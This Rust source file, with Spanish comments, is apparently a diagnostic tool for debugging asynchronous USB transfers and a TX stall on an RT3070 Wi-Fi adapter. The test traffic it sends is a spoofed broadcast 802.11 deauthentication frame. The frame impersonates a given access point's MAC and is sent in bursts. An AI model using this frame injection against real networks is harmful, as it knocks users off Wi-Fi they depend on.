// TX con RX asíncrono siempre pendiente + RX/TX por FFI (diagnóstico cont.123/124).
// Hipótesis: el firmware del RT3070 no consume los URBs bulk OUT de TX
// (acepta 2 y luego NAK permanente, TX_BUSY pegado, TX_STA_CNT*=0) si no hay
// URBs bulk IN (EP 0x81) pendientes en el host — en Linux hay 128 RX URBs
// siempre en vuelo (rt2x00usb); y/o el camino síncrono WinUSB/libusb en
// Windows 26H2 se atasca tras 2 URBs (sospecha xHCI/hotfix, ver cont.124).
// Versión monohilo: los eventos libusb se bombean desde el hilo principal
// entre operaciones (la versión con hilo de eventos dedicado + transfers
// síncronos en el mismo contexto dejó un proceso zombi bloqueado en IRPs).
// TODOS los transfers llevan timeout finito (nunca 0 = infinito).
// Uso: rt3070_txasync <BSSID> [canal] [count] [delay_ms]
//   RT3070_ASYNC_RX=8   URBs IN pendientes (def. 8; 0 = sin RX async)
//   RT3070_ASYNC_OUT=1  someter los OUT a la vez por FFI en vez de write_bulk
//   RT3070_EPTX=01      endpoint OUT (def. 0x01)
//   RT3070_DMA=sano     receta DMA alternativa (ver common::arm_tx_dma)
mod common;

use common::*;
use rusb::ffi;
use rusb::UsbContext;
use std::ffi::c_void;
use std::process::exit;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::Arc;

struct RxShared {
    stop: AtomicBool,
    packets: AtomicUsize,
    bytes: AtomicUsize,
    timeouts: AtomicUsize,
    errors: AtomicUsize,
}

struct TxShared {
    done: AtomicUsize,
    errors: AtomicUsize,
    timeouts: AtomicUsize,
}

extern "system" fn on_rx(transfer: *mut ffi::libusb_transfer) {
    unsafe {
        let t = &*transfer;
        let st = &*(t.user_data as *const RxShared);
        match t.status {
            0 => {
                st.packets.fetch_add(1, Ordering::Relaxed);
                if t.actual_length > 0 {
                    st.bytes.fetch_add(t.actual_length as usize, Ordering::Relaxed);
                }
            }
            2 => {
                st.timeouts.fetch_add(1, Ordering::Relaxed);
            }
            _ => {
                st.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        if !st.stop.load(Ordering::Relaxed) {
            let r = ffi::libusb_submit_transfer(transfer);
            if r != 0 {
                st.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
    }
}

extern "system" fn on_tx(transfer: *mut ffi::libusb_transfer) {
    unsafe {
        let t = &*transfer;
        let st = &*(t.user_data as *const TxShared);
        match t.status {
            0 => {
                st.done.fetch_add(1, Ordering::Relaxed);
            }
            2 => {
                st.timeouts.fetch_add(1, Ordering::Relaxed);
            }
            _ => {
                st.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
    }
}

/// Bombea eventos libusb hasta agotar `ms` (monohilo).
fn pump(ctx: *mut ffi::libusb_context, ms: u64) {
    let deadline = std::time::Instant::now() + std::time::Duration::from_millis(ms);
    while std::time::Instant::now() < deadline {
        let tv = libc::timeval { tv_sec: 0, tv_usec: 10_000 };
        let r = unsafe { ffi::libusb_handle_events_timeout(ctx, &tv) };
        if r < 0 {
            break;
        }
    }
}

fn parse_mac(s: &str) -> [u8; 6] {
    let parts: Vec<u8> =
        s.split([':', '-']).filter_map(|p| u8::from_str_radix(p, 16).ok()).collect();
    if parts.len() != 6 {
        eprintln!("MAC invalida: {s}");
        exit(2);
    }
    [parts[0], parts[1], parts[2], parts[3], parts[4], parts[5]]
}

fn cnt1(h: &rusb::DeviceHandle<rusb::Context>) -> (u32, u32, u32) {
    (
        reg_read(h, 0x170c).unwrap_or(0),
        reg_read(h, 0x1710).unwrap_or(0),
        reg_read(h, TXRXQ_PCNT).unwrap_or(0),
    )
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let bssid = parse_mac(args.get(1).map(|s| s.as_str()).unwrap_or("d8:a7:56:31:bf:13"));
    let chan: u8 = args.get(2).map(|s| s.parse().unwrap_or(1)).unwrap_or(1);
    let count: u32 = args.get(3).map(|s| s.parse().unwrap_or(10)).unwrap_or(10);
    let delay_ms: u64 = args.get(4).map(|s| s.parse().unwrap_or(100)).unwrap_or(100);
    let n_rx: usize = std::env::var("RT3070_ASYNC_RX").ok()
        .and_then(|v| v.parse().ok()).unwrap_or(8);
    let ep_tx: u8 = std::env::var("RT3070_EPTX").ok()
        .and_then(|v| u8::from_str_radix(v.trim_start_matches("0x"), 16).ok())
        .unwrap_or(0x01);
    let async_out = std::env::var("RT3070_ASYNC_OUT").map(|v| v != "0").unwrap_or(false);

    let h = open_rt3070().expect("abrir RT3070");
    // RT3070_RAW=1: NO tocar registros (ni init, ni MAC, ni USB_DMA_CFG):
    // abre y dispara tal cual enumera el chip. Discrimina si NUESTRAS
    // escrituras rompen el drenaje del OUT en el firmware (cont.124).
    let raw = std::env::var("RT3070_RAW").map(|v| v != "0").unwrap_or(false);
    if !raw {
        match init_radio(&h, chan, "") {
            Ok(lines) => { for l in lines { println!("  init: {l}"); } }
            Err(e) => { eprintln!("init FAIL: {e}"); exit(1); }
        }

        // SA/BSSID = AP (spoof de deauth, patrón de deauth.rs).
        let bw0: u32 = u32::from_le_bytes(bssid[0..4].try_into().unwrap());
        let bw1: u32 = (bssid[4] as u32) | ((bssid[5] as u32) << 8);
        let _ = reg_write(&h, MAC_ADDR_DW0, bw0);
        let _ = reg_write(&h, MAC_ADDR_DW1, bw1);
        let _ = reg_write(&h, MAC_BSSID_DW0, bw0);
        let _ = reg_write(&h, MAC_BSSID_DW1, bw1);
        arm_tx_dma(&h);
        let stale = drain_tx_status(&h, 16);
        if !stale.is_empty() {
            println!("  [pre] {} entradas viejas de FIFO descartadas", stale.len());
        }
    } else {
        println!("  RAW: sin init ni escrituras de registro");
    }

    // Frame deauth broadcast (idéntico a deauth.rs).
    let da = [0xffu8; 6];
    let mut f = Vec::new();
    f.extend_from_slice(&[0xC0, 0x00]);
    f.extend_from_slice(&[0x00, 0x00]);
    f.extend_from_slice(&da);
    f.extend_from_slice(&bssid);
    f.extend_from_slice(&bssid);
    f.extend_from_slice(&[0x00, 0x00]);
    f.extend_from_slice(&7u16.to_le_bytes());
    let build_frame = |packet_id: u32| -> Vec<u8> {
        let txwi_full = txwi_bytes(f.len() as u16, false, packet_id);
        let mut payload = Vec::new();
        payload.extend_from_slice(&txwi_full[..txwi_len()]);
        payload.extend_from_slice(&f);
        while payload.len() % 4 != 0 { payload.push(0); }
        let total = payload.len() as u16;
        let info_w0: u32 = (total as u32) | (1 << 24) | (2 << 25);
        let mut out = Vec::new();
        out.extend_from_slice(&info_w0.to_le_bytes());
        out.extend_from_slice(&payload);
        out.extend_from_slice(&[0u8; 4]);
        out
    };

    let ctx_raw = h.context().as_raw();
    let devh = h.as_raw();

    // ── RX asíncrono: N transfers IN siempre pendientes ──────────────────
    let shared = Arc::new(RxShared {
        stop: AtomicBool::new(false),
        packets: AtomicUsize::new(0),
        bytes: AtomicUsize::new(0),
        timeouts: AtomicUsize::new(0),
        errors: AtomicUsize::new(0),
    });
    let mut bufs: Vec<Vec<u8>> = (0..n_rx).map(|_| vec![0u8; 32768]).collect();
    let sd = Arc::as_ptr(&shared) as *mut c_void;
    for buf in bufs.iter_mut() {
        unsafe {
            let tr = ffi::libusb_alloc_transfer(0);
            if tr.is_null() { eprintln!("alloc_transfer RX NULL"); exit(1); }
            ffi::libusb_fill_bulk_transfer(
                tr, devh, 0x81, buf.as_mut_ptr(), buf.len() as i32, on_rx, sd, 3000,
            );
            let r = ffi::libusb_submit_transfer(tr);
            if r != 0 {
                eprintln!("submit RX inicial ERR r={r}");
                exit(1);
            }
        }
    }
    println!("  RX async: {n_rx} URBs IN sometidos (EP 0x81, timeout 3000 ms)");
    pump(ctx_raw, 700);
    let (c0b, c1b, pb) = cnt1(&h);
    println!(
        "  [async-pre] RX pkts={} bytes={} timeouts={} errors={} | TX_STA_CNT0/1=0x{c0b:08x}/0x{c1b:08x} TXRXQ=0x{pb:08x}",
        shared.packets.load(Ordering::Relaxed),
        shared.bytes.load(Ordering::Relaxed),
        shared.timeouts.load(Ordering::Relaxed),
        shared.errors.load(Ordering::Relaxed),
    );

    // ── Ráfaga TX ─────────────────────────────────────────────────────────
    let mut ok = 0u32;
    if async_out {
        let txshared = Arc::new(TxShared {
            done: AtomicUsize::new(0),
            errors: AtomicUsize::new(0),
            timeouts: AtomicUsize::new(0),
        });
        let tsd = Arc::as_ptr(&txshared) as *mut c_void;
        let mut txbufs: Vec<Vec<u8>> = (0..count).map(|i| build_frame((i % 3) + 1)).collect();
        let mut submitted = 0usize;
        for buf in txbufs.iter_mut() {
            unsafe {
                let tr = ffi::libusb_alloc_transfer(0);
                if tr.is_null() { eprintln!("alloc TX NULL"); break; }
                ffi::libusb_fill_bulk_transfer(
                    tr, devh, ep_tx, buf.as_mut_ptr(), buf.len() as i32, on_tx, tsd, 3000,
                );
                let r = ffi::libusb_submit_transfer(tr);
                if r == 0 { submitted += 1; } else {
                    println!("  submit TX ERR r={r}");
                }
            }
        }
        println!("  async OUT: {submitted} URBs sometidos (timeout 3000 ms), bombeando...");
        let deadline = std::time::Instant::now() + std::time::Duration::from_millis(6000);
        loop {
            let d = txshared.done.load(Ordering::Relaxed)
                + txshared.errors.load(Ordering::Relaxed)
                + txshared.timeouts.load(Ordering::Relaxed);
            if d >= submitted || std::time::Instant::now() >= deadline {
                break;
            }
            pump(ctx_raw, 100);
            let _ = delay_ms;
        }
        ok = txshared.done.load(Ordering::Relaxed) as u32;
        println!(
            "  async OUT completados={} errores={} timeouts={}",
            ok,
            txshared.errors.load(Ordering::Relaxed),
            txshared.timeouts.load(Ordering::Relaxed)
        );
    } else {
        for i in 0..count {
            let urb = build_frame((i % 3) + 1);
            match h.write_bulk(ep_tx, &urb, std::time::Duration::from_millis(1000)) {
                Ok(_) => {
                    ok += 1;
                    if i < 5 || i % 10 == 0 { println!("  [{i}] enviado"); }
                }
                Err(e) => println!("  [{i}] ERR {e:?}"),
            }
            pump(ctx_raw, 30);
            for line in drain_tx_status(&h, 8) {
                println!("  [status] {line}");
            }
            std::thread::sleep(std::time::Duration::from_millis(delay_ms));
        }
    }

    pump(ctx_raw, 300);
    let (c0a, c1a, pa) = cnt1(&h);
    println!(
        "\n{ok}/{count} frames escritos | RX pkts={} bytes={} RXtimeouts={} RXerrors={}",
        shared.packets.load(Ordering::Relaxed),
        shared.bytes.load(Ordering::Relaxed),
        shared.timeouts.load(Ordering::Relaxed),
        shared.errors.load(Ordering::Relaxed),
    );
    println!(
        "TX_STA_CNT0 0x{c0b:08x} -> 0x{c0a:08x} | TX_STA_CNT1 0x{c1b:08x} -> 0x{c1a:08x} (delta success={}) | TXRXQ 0x{pb:08x} -> 0x{pa:08x}",
        (c1a & 0xffff).wrapping_sub(c1b & 0xffff)
    );
    shared.stop.store(true, Ordering::Relaxed);
    // Salida directa: transfers vivos en el proceso; exit sin join/graces.
    exit(if ok > 2 { 0 } else { 3 });
}
